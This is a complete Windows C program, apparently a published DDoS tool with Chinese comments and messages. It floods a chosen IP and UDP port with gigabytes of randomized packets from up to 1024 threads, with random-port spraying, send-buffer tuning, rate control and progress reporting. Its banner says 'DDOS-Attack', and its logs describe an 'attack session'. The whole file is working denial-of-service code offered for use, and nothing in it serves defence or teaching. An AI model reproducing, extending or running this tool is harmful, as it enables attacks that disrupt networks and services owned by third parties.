#define _CRT_SECURE_NO_WARNINGS

#ifndef _WIN32_WINNT
#define _WIN32_WINNT 0x0600
#endif

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdarg.h>
#include <limits.h>
#include <errno.h>
#include <math.h>
#include <io.h>
#include <windows.h>
#include <winsock2.h>
#include <ws2tcpip.h>
#include <mmsystem.h>
#include <process.h>
#include <stdbool.h>

#pragma comment(lib, "ws2_32.lib")
#pragma comment(lib, "winmm.lib")

// ======================== 常量 ========================
#define MAX_BURST_SIZE          256
#define MAX_THREADS             1024
#define MAX_RATE_LIMIT          3600.0
#define STAT_FLUSH_INTERVAL     32
#define MAX_GB                  1048576.0
#define SNDBUF_SIZE             (4 * 1024 * 1024)
#define ETA_WINDOW_SIZE         10
#define PROGRESS_POLL_MS        250
#define JOIN_TIMEOUT_MS         10000

// 重试退避
#define BACKOFF_INIT_US         10
#define BACKOFF_MAX_US          1000
#define BUSYWAIT_THRESHOLD_US   1000  // 超过此值用 Sleep

// ======================== 平台层 ========================
// 自实现 strdup（避免 Windows 专属 _strdup）
static char *my_strdup(const char *s) {
    if (!s) return NULL;
    size_t len = strlen(s) + 1;
    char *p = (char *)malloc(len);
    if (p) memcpy(p, s, len);
    return p;
}

// 单调纳秒级时间（基于 QPC）
static double now_seconds(void) {
    static LARGE_INTEGER freq;
    static int init = 0;
    if (!init) {
        QueryPerformanceFrequency(&freq);
        init = 1;
    }
    LARGE_INTEGER t;
    QueryPerformanceCounter(&t);
    return (double)t.QuadPart / (double)freq.QuadPart;
}

// 精确忙等 us 微秒
static void busy_wait_us(int us) {
    if (us <= 0) return;
    if (us >= BUSYWAIT_THRESHOLD_US) {
        Sleep((DWORD)(us / 1000));
        return;
    }
    LARGE_INTEGER freq, start, now;
    QueryPerformanceFrequency(&freq);
    QueryPerformanceCounter(&start);
    LONGLONG target = (LONGLONG)us * freq.QuadPart / 1000000;
    do {
        QueryPerformanceCounter(&now);
    } while ((now.QuadPart - start.QuadPart) < target);
}

// ======================== 配置 ========================
typedef struct {
    char *target_ip;
    int target_port;
    long long total_packets;
    int packet_size;
    int num_threads;
    int burst_size;
    double rate_limit;
    int duration;
    int src_port_base;
    bool random_target_port;
    bool no_prealloc;
    char *log_file;
    bool no_interactive;
    int max_retries;
} Config;

static Config g_config;

// ======================== 全局统计（原子操作） ========================
static volatile LONG64 total_sent = 0;
static volatile LONG64 total_bytes = 0;
static volatile LONG64 total_dropped = 0;

static volatile LONG stop_flag = 0;

// 错误分类（5 类）
static volatile LONG64 err_wouldblock = 0;
static volatile LONG64 err_net_unreach = 0;
static volatile LONG64 err_host_unreach = 0;
static volatile LONG64 err_buffer_full = 0;
static volatile LONG64 err_other = 0;

#define SET_STOP()          InterlockedExchange(&stop_flag, 1)
#define IS_STOPPED()        (InterlockedCompareExchange(&stop_flag, 0, 0) != 0)
#define GET_SENT()          InterlockedCompareExchange64(&total_sent, 0, 0)
#define GET_BYTES()         InterlockedCompareExchange64(&total_bytes, 0, 0)
#define GET_DROPPED()       InterlockedCompareExchange64(&total_dropped, 0, 0)

// ======================== 预分配地址数组 ========================
static struct sockaddr_in *port_addrs = NULL;

// ======================== 日志 ========================
static FILE *log_fp = NULL;

static void log_msg(const char *fmt, ...) {
    va_list args;
    va_start(args, fmt);
    vprintf(fmt, args);
    va_end(args);

    if (log_fp) {
        va_list args2;
        va_start(args2, fmt);
        vfprintf(log_fp, fmt, args2);
        va_end(args2);
        fflush(log_fp);
    }
}

// ======================== Ctrl+C 处理器 ========================
static BOOL WINAPI console_ctrl_handler(DWORD ctrl_type) {
    if (ctrl_type == CTRL_C_EVENT || ctrl_type == CTRL_BREAK_EVENT) {
        SET_STOP();
        log_msg("\n[!] 收到 Ctrl+C，正在停止...\n");
        return TRUE;
    }
    return FALSE;
}

// ======================== 清屏 / 横幅 ========================
static void clear_screen(void) {
    system("cls");
}

static void show_banner(void) {
    clear_screen();
    printf("MMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMM   Sucodesu\n");
    printf("M       MMM M       MMM MMM     MMM MM       MM   Sucodesu\n");
    printf("M  MMMM   M M  MMMM   M M   MMM   M M  MMMMM  M   Sucodesu\n");
    printf("M  MMMMM  M M  MMMMM  M M  MMMMM  M M        MM   Sucodesu\n");
    printf("M  MMMMM  M M  MMMMM  M M  MMMMM  M MMMMMMM   M   Sucodesu\n");
    printf("M  MMMM   M M  MMMM   M M   MMM   M M   MMM   M   Sucodesu\n");
    printf("M        MM M        MM MMM     MMM MM       MM   Sucodesu\n");
    printf("MMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMM   Sucodesu\n");
    printf("\n");
    printf("======================= 警告 ========================\n");
    printf("你正在跨越法律和道德的边界。请立即退出，或等待 3 秒后启动。\n");
    printf("====================================================\n");
    Sleep(1000);
    for (int i = 3; i > 0; i--) { printf("%d\n", i); Sleep(1000); }
    printf("启动中...\n");
    Sleep(500);

    clear_screen();
    int ret = system("figlet DDOS-Attack 2>nul");
    if (ret != 0) {
        printf(" ____  ____   ___  ____          _   _   _             _     \n");
        printf("|  _ \\|  _ \\ / _ \\/ ___|        / \\ | |_| |_ __ _  ___| | __ \n");
        printf("| | | | | | | | | \\___ \\ _____ / _ \\| __| __/ _` |/ __| |/ / \n");
        printf("| |_| | |_| | |_| |___) |_____/ ___ \\ |_| || (_| | (__|   <  \n");
        printf("|____/|____/ \\___/|____/     /_/   \\_\\__|\\__\\__,_|\\___|_|\\_\\ \n");
    }
    printf("作者  : Su-StackTrace\n");
    printf("GitHub: https://github.com/BC-809/DDoS-Attack_t3g85hxb670.git\n\n");
}

// ======================== 用法 ========================
static void print_usage(const char *prog) {
    fprintf(stderr,
        "用法: %s -t <目标IP> -p <端口> -g <GB> [选项]\n"
        "  -t, --target        目标 IP\n"
        "  -p, --port          目标 UDP 端口\n"
        "  -g, --gb            总流量（GB）\n"
        "  -P, --processes     线程数（默认 4，最大 %d）\n"
        "  -T  --threads       同 -P\n"
        "  -b, --burst         每令牌桶突发包数（默认 50，最大 %d）\n"
        "  -r, --rate          每突发秒数（令牌桶补充，默认 0，最大 %.0f）\n"
        "  -d, --duration      持续时间（秒，0 表示直到发完）\n"
        "  -s, --src-port      源端口基数（每个线程偏移）\n"
        "      --size          包大小（字节，64-65507，默认 1490）\n"
        "      --random-port   每个包随机目标端口\n"
        "      --no-prealloc   禁用预分配\n"
        "      --log           日志文件路径\n"
        "      --no-interactive跳过确认\n"
        "      --max-retries   最大重试次数（默认 3）\n"
        "  -h, --help          显示本帮助\n",
        prog, MAX_THREADS, MAX_BURST_SIZE, MAX_RATE_LIMIT);
    exit(1);
}

// ======================== 严格数值解析 ========================
static bool parse_int(const char *s, long long minv, long long maxv, long long *out) {
    if (!s || !*s) return false;
    errno = 0;
    char *end = NULL;
    long long v = strtoll(s, &end, 10);
    if (errno == ERANGE) return false;
    if (end == s || *end != '\0') return false;
    if (v < minv || v > maxv) return false;
    *out = v;
    return true;
}

static bool parse_double(const char *s, double minv, double maxv, double *out) {
    if (!s || !*s) return false;
    errno = 0;
    char *end = NULL;
    double v = strtod(s, &end);
    if (errno == ERANGE) return false;
    if (end == s || *end != '\0') return false;
    if (v < minv || v > maxv) return false;
    *out = v;
    return true;
}

// ======================== 参数解析 ========================
static void parse_args(int argc, char **argv) {
    memset(&g_config, 0, sizeof(g_config));
    g_config.packet_size = 1490;
    g_config.num_threads = 4;
    g_config.burst_size = 50;
    g_config.rate_limit = 0.0;
    g_config.duration = 0;
    g_config.src_port_base = -1;
    g_config.random_target_port = false;
    g_config.no_prealloc = false;
    g_config.no_interactive = false;
    g_config.max_retries = 3;

    double gb = 0.0;
    long long ll_tmp = 0;

    for (int i = 1; i < argc; i++) {
        char *arg = argv[i];

        if (strcmp(arg, "-h") == 0 || strcmp(arg, "--help") == 0) {
            print_usage(argv[0]);
        }
        else if (strcmp(arg, "-t") == 0 || strcmp(arg, "--target") == 0) {
            if (i + 1 >= argc) { fprintf(stderr, "-t 缺少参数\n"); exit(1); }
            free(g_config.target_ip);
            g_config.target_ip = my_strdup(argv[++i]);
            if (!g_config.target_ip) { fprintf(stderr, "内存分配失败\n"); exit(1); }
        }
        else if (strcmp(arg, "-p") == 0 || strcmp(arg, "--port") == 0) {
            if (i + 1 >= argc) { fprintf(stderr, "-p 缺少参数\n"); exit(1); }
            if (!parse_int(argv[++i], 1, 65535, &ll_tmp)) {
                fprintf(stderr, "-p 端口必须为 1-65535，实际: %s\n", argv[i]); exit(1);
            }
            g_config.target_port = (int)ll_tmp;
        }
        else if (strcmp(arg, "-g") == 0 || strcmp(arg, "--gb") == 0) {
            if (i + 1 >= argc) { fprintf(stderr, "-g 缺少参数\n"); exit(1); }
            if (!parse_double(argv[++i], 0.000001, MAX_GB, &gb)) {
                fprintf(stderr, "-g 流量必须为 0.000001 - %.0f GB，实际: %s\n", MAX_GB, argv[i]);
                exit(1);
            }
        }
        else if (strcmp(arg, "-P") == 0 || strcmp(arg, "--processes") == 0 ||
                 strcmp(arg, "-T") == 0 || strcmp(arg, "--threads") == 0) {
            if (i + 1 >= argc) { fprintf(stderr, "%s 缺少参数\n", arg); exit(1); }
            if (!parse_int(argv[++i], 1, MAX_THREADS, &ll_tmp)) {
                fprintf(stderr, "%s 线程数必须为 1-%d，实际: %s\n", arg, MAX_THREADS, argv[i]);
                exit(1);
            }
            g_config.num_threads = (int)ll_tmp;
        }
        else if (strcmp(arg, "-b") == 0 || strcmp(arg, "--burst") == 0) {
            if (i + 1 >= argc) { fprintf(stderr, "-b 缺少参数\n"); exit(1); }
            if (!parse_int(argv[++i], 1, MAX_BURST_SIZE, &ll_tmp)) {
                fprintf(stderr, "-b 突发大小必须为 1-%d，实际: %s\n", MAX_BURST_SIZE, argv[i]);
                exit(1);
            }
            g_config.burst_size = (int)ll_tmp;
        }
        else if (strcmp(arg, "-r") == 0 || strcmp(arg, "--rate") == 0) {
            if (i + 1 >= argc) { fprintf(stderr, "-r 缺少参数\n"); exit(1); }
            if (!parse_double(argv[++i], 0.0, MAX_RATE_LIMIT, &g_config.rate_limit)) {
                fprintf(stderr, "-r 速率必须为 0-%.0f 秒，实际: %s\n", MAX_RATE_LIMIT, argv[i]);
                exit(1);
            }
        }
        else if (strcmp(arg, "-d") == 0 || strcmp(arg, "--duration") == 0) {
            if (i + 1 >= argc) { fprintf(stderr, "-d 缺少参数\n"); exit(1); }
            if (!parse_int(argv[++i], 0, 86400 * 7, &ll_tmp)) {
                fprintf(stderr, "-d 持续时间必须为 0-604800 秒，实际: %s\n", argv[i]); exit(1);
            }
            g_config.duration = (int)ll_tmp;
        }
        else if (strcmp(arg, "-s") == 0 || strcmp(arg, "--src-port") == 0) {
            if (i + 1 >= argc) { fprintf(stderr, "-s 缺少参数\n"); exit(1); }
            if (!parse_int(argv[++i], -1, 65535, &ll_tmp) || ll_tmp == 0) {
                fprintf(stderr, "-s 源端口必须为 -1 或 1-65535，实际: %s\n", argv[i]); exit(1);
            }
            g_config.src_port_base = (int)ll_tmp;
        }
        else if (strcmp(arg, "--size") == 0) {
            if (i + 1 >= argc) { fprintf(stderr, "--size 缺少参数\n"); exit(1); }
            if (!parse_int(argv[++i], 64, 65507, &ll_tmp)) {
                fprintf(stderr, "--size 包大小必须为 64-65507，实际: %s\n", argv[i]); exit(1);
            }
            g_config.packet_size = (int)ll_tmp;
        }
        else if (strcmp(arg, "--random-port") == 0) { g_config.random_target_port = true; }
        else if (strcmp(arg, "--no-prealloc") == 0)  { g_config.no_prealloc = true; }
        else if (strcmp(arg, "--log") == 0) {
            if (i + 1 >= argc) { fprintf(stderr, "--log 缺少参数\n"); exit(1); }
            free(g_config.log_file);
            g_config.log_file = my_strdup(argv[++i]);
            if (!g_config.log_file) { fprintf(stderr, "内存分配失败\n"); exit(1); }
        }
        else if (strcmp(arg, "--no-interactive") == 0) { g_config.no_interactive = true; }
        else if (strcmp(arg, "--max-retries") == 0) {
            if (i + 1 >= argc) { fprintf(stderr, "--max-retries 缺少参数\n"); exit(1); }
            if (!parse_int(argv[++i], 0, 1000, &ll_tmp)) {
                fprintf(stderr, "--max-retries 必须为 0-1000，实际: %s\n", argv[i]); exit(1);
            }
            g_config.max_retries = (int)ll_tmp;
        }
        else {
            fprintf(stderr, "未知参数: %s\n", arg);
            print_usage(argv[0]);
        }
    }

    if (!g_config.target_ip || g_config.target_port == 0 || gb <= 0.0) {
        fprintf(stderr, "缺少必需的参数（-t, -p, -g）。\n");
        print_usage(argv[0]);
    }

    // long double 避免超大 GB 的浮点精度丢失
    long double total_bytes_ld = (long double)gb * 1024.0L * 1024.0L * 1024.0L;
    long double total_packets_ld = total_bytes_ld / (long double)g_config.packet_size;
    if (total_packets_ld < 1.0L || total_packets_ld > 9.0e15L) {
        fprintf(stderr, "流量换算后包数超出合理范围: %.0Lf\n", total_packets_ld);
        exit(1);
    }
    g_config.total_packets = (long long)total_packets_ld;
}

// ======================== 令牌桶（每线程独立，无锁） ========================
typedef struct {
    double tokens;
    double rate;        // 每秒令牌数
    double capacity;
    double last_refill;
} TokenBucket;

static void tb_init(TokenBucket *tb, double burst_seconds, int burst_size) {
    if (burst_seconds > 0.0 && burst_size > 0) {
        double rate = (double)burst_size / burst_seconds;
        if (rate < 0.001) rate = 0.001;
        tb->rate = rate;
        tb->capacity = (double)burst_size * 2.0;
    } else {
        tb->rate = 0.0;
        tb->capacity = 0.0;
    }
    tb->tokens = tb->capacity;
    tb->last_refill = now_seconds();
}

// 获取 1 个令牌；返回 0 表示已获取，返回需要等待的 us
static int tb_acquire(TokenBucket *tb) {
    if (tb->rate <= 0.0) return 0;
    double now = now_seconds();
    double elapsed = now - tb->last_refill;
    if (elapsed > 0) {
        tb->tokens += elapsed * tb->rate;
        if (tb->tokens > tb->capacity) tb->tokens = tb->capacity;
        tb->last_refill = now;
    }
    if (tb->tokens >= 1.0) {
        tb->tokens -= 1.0;
        return 0;
    }
    double needed = 1.0 - tb->tokens;
    double wait_s = needed / tb->rate;
    int wait_us = (int)(wait_s * 1000000.0);
    if (wait_us < 1) wait_us = 1;
    return wait_us;
}

// ======================== 本地统计（每线程，增量） ========================
typedef struct {
    long long sent;
    long long bytes;
    long long dropped;
    long long last_sent;
    long long last_bytes;
    long long last_dropped;
    long long last_flush;
} LocalStats;

static void ls_init(LocalStats *s) { memset(s, 0, sizeof(*s)); }

static void ls_flush(LocalStats *s) {
    long long d_sent = s->sent - s->last_sent;
    long long d_bytes = s->bytes - s->last_bytes;
    long long d_dropped = s->dropped - s->last_dropped;
    if (d_sent > 0)    InterlockedAdd64(&total_sent, d_sent);
    if (d_bytes > 0)   InterlockedAdd64(&total_bytes, d_bytes);
    if (d_dropped > 0) InterlockedAdd64(&total_dropped, d_dropped);
    s->last_sent = s->sent;
    s->last_bytes = s->bytes;
    s->last_dropped = s->dropped;
}

static void ls_after_send(LocalStats *s, int pkt_size) {
    s->sent++;
    s->bytes += pkt_size;
    if (s->sent - s->last_flush >= STAT_FLUSH_INTERVAL) {
        ls_flush(s);
        s->last_flush = s->sent;
    }
}

static void ls_after_drop(LocalStats *s) { s->dropped++; }

// ======================== 带指数退避的发送 ========================
// 仅对 WSAEWOULDBLOCK 重试。退避：10us → 20us → ... → 1ms 上限。
// 其他错误分类并立即计数。
static bool send_with_retry(SOCKET sockfd, const void *buf, size_t len,
                            const struct sockaddr *dest, socklen_t addrlen,
                            int max_retries) {
    int attempts = 0;
    int backoff_us = BACKOFF_INIT_US;

    while (attempts < max_retries) {
        int n = sendto(sockfd, (const char *)buf, (int)len, 0, dest, addrlen);
        if (n > 0) return true;
        if (n == SOCKET_ERROR) {
            int err = WSAGetLastError();
            if (err == WSAEWOULDBLOCK) {
                InterlockedIncrement64(&err_wouldblock);
                attempts++;
                busy_wait_us(backoff_us);
                backoff_us *= 2;
                if (backoff_us > BACKOFF_MAX_US) backoff_us = BACKOFF_MAX_US;
                continue;
            }
            // 分类真实错误
            if (err == WSAENETUNREACH)        InterlockedIncrement64(&err_net_unreach);
            else if (err == WSAEHOSTUNREACH)  InterlockedIncrement64(&err_host_unreach);
            else if (err == WSAENOBUFS)       InterlockedIncrement64(&err_buffer_full);
            else                              InterlockedIncrement64(&err_other);
            return false;
        }
        attempts++;
    }
    return false;
}

// ======================== 线程函数 ========================
static unsigned __stdcall sender_thread(void *arg) {
    long thread_id = (long)arg;

    SOCKET sockfd = socket(AF_INET, SOCK_DGRAM, 0);
    if (sockfd == INVALID_SOCKET) {
        log_msg("线程 %ld: socket 创建失败 (%d)\n", thread_id, WSAGetLastError());
        return 1;
    }

    // 非阻塞
    u_long nonblocking = 1;
    ioctlsocket(sockfd, FIONBIO, &nonblocking);

    // 增大发送缓冲区（减少 WSAEWOULDBLOCK）
    int sndbuf = SNDBUF_SIZE;
    if (setsockopt(sockfd, SOL_SOCKET, SO_SNDBUF,
                   (const char *)&sndbuf, sizeof(sndbuf)) == SOCKET_ERROR) {
        log_msg("线程 %ld: 设置 SO_SNDBUF 失败 (%d)\n", thread_id, WSAGetLastError());
    }

    // 绑定源端口
    if (g_config.src_port_base >= 0) {
        int src_port = g_config.src_port_base + (int)thread_id;
        if (src_port > 65535) {
            log_msg("线程 %ld: 源端口 %d 超出范围，改用随机端口\n",
                    thread_id, src_port);
        } else {
            struct sockaddr_in sa = {0};
            sa.sin_family = AF_INET;
            sa.sin_port = htons((u_short)src_port);
            sa.sin_addr.s_addr = INADDR_ANY;
            if (bind(sockfd, (struct sockaddr *)&sa, sizeof(sa)) == SOCKET_ERROR) {
                log_msg("线程 %ld: 绑定端口 %d 失败 (%d)，改用随机端口\n",
                        thread_id, src_port, WSAGetLastError());
            }
        }
    }

    struct sockaddr_in target_addr = {0};
    target_addr.sin_family = AF_INET;
    target_addr.sin_port = htons((u_short)g_config.target_port);
    inet_pton(AF_INET, g_config.target_ip, &target_addr.sin_addr);

    // 载荷缓冲
    unsigned char *payload = (unsigned char *)malloc(g_config.packet_size);
    if (!payload) {
        closesocket(sockfd);
        log_msg("线程 %ld: malloc 失败\n", thread_id);
        return 1;
    }

    // 填充随机数据
    unsigned int seed = 0;
    rand_s(&seed);
    seed ^= (unsigned int)GetTickCount() ^ (unsigned int)thread_id;
    for (int i = 0; i < g_config.packet_size; i++) {
        payload[i] = (unsigned char)(rand_r(&seed) & 0xff);
    }

    // 本线程负责的包数
    long long packets_to_send = g_config.total_packets / g_config.num_threads;
    if (thread_id < g_config.total_packets % g_config.num_threads) {
        packets_to_send++;
    }

    LocalStats st;
    ls_init(&st);

    TokenBucket tb;
    tb_init(&tb, g_config.rate_limit, g_config.burst_size);

    uint64_t pkt_counter = 0;

    while (!IS_STOPPED() && st.sent < packets_to_send) {
        // 令牌桶：平滑限速（替代 burst+sleep）
        int wait_us = tb_acquire(&tb);
        if (wait_us > 0) {
            busy_wait_us(wait_us);
            continue;
        }

        // 每包变异：尾 8 字节计数器，头 16 字节异或
        if (g_config.packet_size >= 8) {
            memcpy(payload + g_config.packet_size - 8, &pkt_counter, 8);
        }
        if (g_config.packet_size >= 24) {
            for (int i = 0; i < 16; i++) {
                payload[i] ^= (unsigned char)(seed & 0xFF);
                seed = seed * 1103515245u + 12345u;
            }
        }
        pkt_counter++;

        // 选择目标地址
        struct sockaddr_in ta = target_addr;
        if (g_config.random_target_port) {
            int port = 1 + (rand_r(&seed) % 65535);
            if (g_config.no_prealloc || port_addrs == NULL) {
                ta.sin_port = htons((u_short)port);
            } else {
                ta = port_addrs[port];
            }
        }

        bool ok = send_with_retry(sockfd, payload, g_config.packet_size,
                                  (struct sockaddr *)&ta, sizeof(ta),
                                  g_config.max_retries);
        if (ok) {
            ls_after_send(&st, g_config.packet_size);
        } else {
            ls_after_drop(&st);
        }
    }

    ls_flush(&st);
    free(payload);
    closesocket(sockfd);
    return 0;
}

// ======================== ETA 滑动窗口 ========================
typedef struct {
    double times[ETA_WINDOW_SIZE];
    long long sends[ETA_WINDOW_SIZE];
    int idx;
    int count;
} EtaWindow;

static void eta_init(EtaWindow *w) { memset(w, 0, sizeof(*w)); }

static void eta_push(EtaWindow *w, double t, long long s) {
    w->times[w->idx] = t;
    w->sends[w->idx] = s;
    w->idx = (w->idx + 1) % ETA_WINDOW_SIZE;
    if (w->count < ETA_WINDOW_SIZE) w->count++;
}

static double eta_compute(EtaWindow *w, double now, long long sent, long long total) {
    if (w->count < 2) return 0.0;
    int oldest = (w->idx - w->count + ETA_WINDOW_SIZE) % ETA_WINDOW_SIZE;
    double dt = now - w->times[oldest];
    long long ds = sent - w->sends[oldest];
    if (dt <= 0 || ds <= 0) return 0.0;
    double rate = (double)ds / dt;
    if (rate <= 0) return 0.0;
    return (double)(total - sent) / rate;
}

// ======================== 主函数 ========================
int main(int argc, char **argv) {
    // 提升 Sleep 精度到 1ms
    timeBeginPeriod(1);

    WSADATA wsa;
    if (WSAStartup(MAKEWORD(2, 2), &wsa) != 0) {
        fprintf(stderr, "WSAStartup 失败\n");
        timeEndPeriod(1);
        return 1;
    }

    parse_args(argc, argv);

    if (g_config.log_file) {
        log_fp = fopen(g_config.log_file, "a");
        if (!log_fp) {
            fprintf(stderr, "警告: 无法打开日志文件 '%s'，继续运行。\n", g_config.log_file);
        } else {
            time_t now = time(NULL);
            fprintf(log_fp, "\n--- 攻击会话开始于 %s", ctime(&now));
            fflush(log_fp);
        }
    }

    SetConsoleCtrlHandler(console_ctrl_handler, TRUE);
    show_banner();

    struct sockaddr_in test_addr = {0};
    if (inet_pton(AF_INET, g_config.target_ip, &test_addr.sin_addr) != 1) {
        log_msg("[!] 无效的目标 IP。\n");
        goto cleanup;
    }
    if (g_config.target_port < 1 || g_config.target_port > 65535) {
        log_msg("[!] 端口超出范围。\n");
        goto cleanup;
    }

    if (g_config.random_target_port && !g_config.no_prealloc) {
        port_addrs = (struct sockaddr_in *)malloc(65536 * sizeof(struct sockaddr_in));
        if (!port_addrs) {
            log_msg("[!] 预分配失败，回退到非预分配模式。\n");
            g_config.no_prealloc = true;
        } else {
            memset(port_addrs, 0, 65536 * sizeof(struct sockaddr_in));
            for (int i = 1; i <= 65535; i++) {
                port_addrs[i].sin_family = AF_INET;
                port_addrs[i].sin_port = htons((u_short)i);
                port_addrs[i].sin_addr = test_addr.sin_addr;
            }
            log_msg("[>] 随机端口预分配已启用 (65535 个地址)。\n");
        }
    }

    log_msg("\n[>] 攻击摘要:\n");
    log_msg("    目标: %s:%d (UDP)\n", g_config.target_ip, g_config.target_port);
    log_msg("    总包数: %lld\n", g_config.total_packets);
    log_msg("    包大小: %d 字节\n", g_config.packet_size);
    log_msg("    线程数: %d\n", g_config.num_threads);
    if (g_config.src_port_base >= 0)
        log_msg("    源端口基数: %d (每个线程偏移)\n", g_config.src_port_base);
    if (g_config.rate_limit > 0.0)
        log_msg("    令牌桶速率: 每线程约 %.0f pps (burst=%d, 补充周期 %.3f 秒)\n",
                g_config.burst_size / g_config.rate_limit, g_config.burst_size, g_config.rate_limit);
    if (g_config.duration > 0)
        log_msg("    持续时间: %d 秒\n", g_config.duration);
    if (g_config.random_target_port) {
        log_msg("    随机目标端口: 开启%s\n",
                (port_addrs && !g_config.no_prealloc) ? " (已预分配)" : "");
    }
    log_msg("    突发大小: %d\n", g_config.burst_size);
    log_msg("    最大重试: %d\n", g_config.max_retries);
    log_msg("    SO_SNDBUF: %d 字节\n", SNDBUF_SIZE);
    log_msg("    非阻塞 socket: 已启用\n");
    log_msg("    注意: \"发送包数\" 表示内核缓冲区已接收，不代表抵达目标。\n");
    log_msg("          UDP 不可靠，没有 ACK。\n");
    log_msg("    sendmmsg: Windows 不支持（回退到 sendto 循环）\n");

    if (!g_config.no_interactive) {
        printf("\n[!] 确认攻击 (yes/no): ");
        fflush(stdout);
        char buf[32];
        if (!fgets(buf, sizeof(buf), stdin)) {
            log_msg("[>] 已取消。\n");
            goto cleanup;
        }
        char *nl = strchr(buf, '\n');
        if (nl) *nl = '\0';
        if (strcmp(buf, "yes") != 0) {
            log_msg("[>] 已取消。\n");
            goto cleanup;
        }
    }

    HANDLE *threads = (HANDLE *)malloc(g_config.num_threads * sizeof(HANDLE));
    if (!threads) {
        log_msg("[!] 线程分配失败\n");
        goto cleanup;
    }
    memset(threads, 0, g_config.num_threads * sizeof(HANDLE));

    LARGE_INTEGER freq, start_ts, now_ts;
    QueryPerformanceFrequency(&freq);
    QueryPerformanceCounter(&start_ts);

    int created = 0;
    for (int i = 0; i < g_config.num_threads; i++) {
        threads[i] = (HANDLE)_beginthreadex(NULL, 0, sender_thread, (void *)(long)i, 0, NULL);
        if (!threads[i]) {
            log_msg("[!] 创建线程 %d 失败\n", i);
            break;
        }
        created++;
    }

    if (created < g_config.num_threads) {
        SET_STOP();
        log_msg("[!] 部分线程创建失败，等待已创建线程退出...\n");
        if (created > 0) {
            WaitForMultipleObjects(created, threads, TRUE, JOIN_TIMEOUT_MS);
        }
        for (int i = 0; i < created; i++) {
            if (threads[i]) {
                // 先尝试优雅 join，必要时才强杀
                DWORD rc = WaitForSingleObject(threads[i], 0);
                if (rc == WAIT_TIMEOUT) {
                    log_msg("[!] 强制终止卡死线程 %d\n", i);
                    TerminateThread(threads[i], 1);
                }
                CloseHandle(threads[i]);
            }
        }
        free(threads);
        goto cleanup;
    }

    // 进度监控
    int is_tty = _isatty(_fileno(stdout));
    char progress_end = is_tty ? '\r' : '\n';
    EtaWindow eta_w;
    eta_init(&eta_w);
    DWORD last_poll_ms = GetTickCount();

    while (!IS_STOPPED()) {
        long long sent = GET_SENT();
        if (sent >= g_config.total_packets) break;

        DWORD now_ms = GetTickCount();
        if (now_ms - last_poll_ms < PROGRESS_POLL_MS) {
            Sleep(10);
            continue;
        }
        last_poll_ms = now_ms;

        QueryPerformanceCounter(&now_ts);
        double elapsed = (double)(now_ts.QuadPart - start_ts.QuadPart) / freq.QuadPart;

        if (g_config.duration > 0 && elapsed >= g_config.duration) {
            SET_STOP();
            break;
        }

        if (sent > 0) {
            double progress = (double)sent / g_config.total_packets * 100.0;
            int bar_len = 30;
            int filled = (int)(bar_len * progress / 100.0);
            if (filled < 0) filled = 0;
            if (filled > bar_len) filled = bar_len;
            char bar[31];
            memset(bar, '=', filled);
            memset(bar + filled, '-', bar_len - filled);
            bar[bar_len] = '\0';

            eta_push(&eta_w, elapsed, sent);
            double eta = eta_compute(&eta_w, elapsed, sent, g_config.total_packets);
            double rate = (double)sent / elapsed;
            double data_gb = (double)GET_BYTES() / (1024.0 * 1024 * 1024);
            long long dropped = GET_DROPPED();

            printf("[%s] %.1f%% | %lld/%lld 包 | %.3f GB | 速率: %.1f pps | 丢弃: %lld | 剩余时间: %.0fs%c",
                   bar, progress, sent, g_config.total_packets, data_gb, rate, dropped, eta,
                   progress_end);
            fflush(stdout);
        }
    }

    SET_STOP();
    if (is_tty) printf("\n");

    // 等待所有线程，卡死的强杀
    for (int i = 0; i < g_config.num_threads; i++) {
        if (!threads[i]) continue;
        DWORD rc = WaitForSingleObject(threads[i], JOIN_TIMEOUT_MS);
        if (rc == WAIT_TIMEOUT) {
            log_msg("[!] 线程 %d 卡死超过 %dms，强制终止\n", i, JOIN_TIMEOUT_MS);
            TerminateThread(threads[i], 1);
        }
        CloseHandle(threads[i]);
    }
    free(threads);

    QueryPerformanceCounter(&now_ts);
    double elapsed = (double)(now_ts.QuadPart - start_ts.QuadPart) / freq.QuadPart;
    long long final_sent = GET_SENT();
    long long final_bytes = GET_BYTES();
    long long final_dropped = GET_DROPPED();

    log_msg("\n[>] 攻击结束。\n");
    log_msg("    发送包数 (内核已接收): %lld\n", final_sent);
    log_msg("    丢弃包数: %lld\n", final_dropped);
    log_msg("    总数据量: %.4f GB\n", (double)final_bytes / (1024.0 * 1024 * 1024));
    log_msg("    耗时: %.2f 秒\n", elapsed);
    if (elapsed > 0.0) {
        log_msg("    平均速率: %.1f pps\n", (double)final_sent / elapsed);
    }
    log_msg("\n[>] 错误分类:\n");
    log_msg("    WSAEWOULDBLOCK 重试   : %lld\n", InterlockedCompareExchange64(&err_wouldblock, 0, 0));
    log_msg("    WSAENETUNREACH (网络) : %lld\n", InterlockedCompareExchange64(&err_net_unreach, 0, 0));
    log_msg("    WSAEHOSTUNREACH (主机): %lld\n", InterlockedCompareExchange64(&err_host_unreach, 0, 0));
    log_msg("    WSAENOBUFS (缓冲区满) : %lld\n", InterlockedCompareExchange64(&err_buffer_full, 0, 0));
    log_msg("    其他                  : %lld\n", InterlockedCompareExchange64(&err_other, 0, 0));
    log_msg("    注意: 发送包数不是送达确认。\n");

cleanup:
    if (port_addrs)       { free(port_addrs);       port_addrs = NULL; }
    if (g_config.target_ip){ free(g_config.target_ip); g_config.target_ip = NULL; }
    if (g_config.log_file){ free(g_config.log_file); g_config.log_file = NULL; }
    if (log_fp)           { fclose(log_fp);         log_fp = NULL; }
    WSACleanup();
    timeEndPeriod(1);
    return 0;
}
